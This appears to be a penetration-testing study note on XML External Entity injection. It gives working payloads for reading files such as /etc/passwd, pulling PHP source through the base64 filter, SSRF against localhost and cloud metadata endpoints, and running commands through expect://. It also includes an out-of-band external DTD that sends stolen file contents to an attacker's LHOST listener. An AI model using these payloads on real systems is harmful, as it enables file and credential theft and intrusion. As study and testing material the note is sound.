---
tags: [web]
---
# XXE (XML External Entity Injection)

> When an app parses XML you control and processes external entities, you can read files, SSRF, and sometimes
> reach RCE.
> Related: [[Web MOC]] · [[Local and Remote File Inclusion]] · [[Reverse and Bind Shells]]

## The mechanism
XML lets you define *entities* — including **external** ones that pull content from a URI. A parser that
resolves them will happily fetch local files or internal URLs on your behalf:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```
If `&xxe;` gets reflected back, you just read `/etc/passwd`.

## Where XML input hides
- Obvious: SOAP APIs, `Content-Type: application/xml` / `text/xml`, SAML, RSS, SVG uploads, `.docx`/`.xlsx`
  (they're XML zips), config imports.
- Subtle: an endpoint that *also* accepts XML if you change the `Content-Type` from JSON to XML.

## Classic file read (in-band)
Intercept a request that sends XML (Burp), inject the DOCTYPE, and read a reflected field:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<userInfo><username>&xxe;</username></userInfo>
```
Read PHP source (which breaks naive file reads) via the base64 filter:
```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
```

## Blind / out-of-band (OOB) XXE
No reflection? Exfiltrate to a server you control using an external DTD:
```xml
<!DOCTYPE r [
  <!ENTITY % ext SYSTEM "http://LHOST/evil.dtd"> %ext;
]>
```
`evil.dtd` on your box:
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://LHOST/?d=%file;'>">
%eval; %exfil;
```
The parser fetches your DTD, reads the file, and sends it back in a URL to your listener. Confirm reachability
first with a simple `http://LHOST/ping` entity + `python3 -m http.server`.

## SSRF via XXE
Point the entity at internal services/metadata:
```xml
<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">   # cloud metadata
```
Great for reaching services bound to localhost. → [[Pivoting MOC]]

## Toward RCE
- PHP with `expect` module: `<!ENTITY xxe SYSTEM "expect://id">`.
- Read config → creds → reuse. → [[Password Attacks MOC]]

## Pitfalls  #rabbit-hole
- Modern parsers disable external entities → blind/OOB may still work; test both.
- File contains `<`/`&` → in-band read breaks; use `php://filter` base64 or OOB.
- Forgetting to try flipping a JSON endpoint to XML.
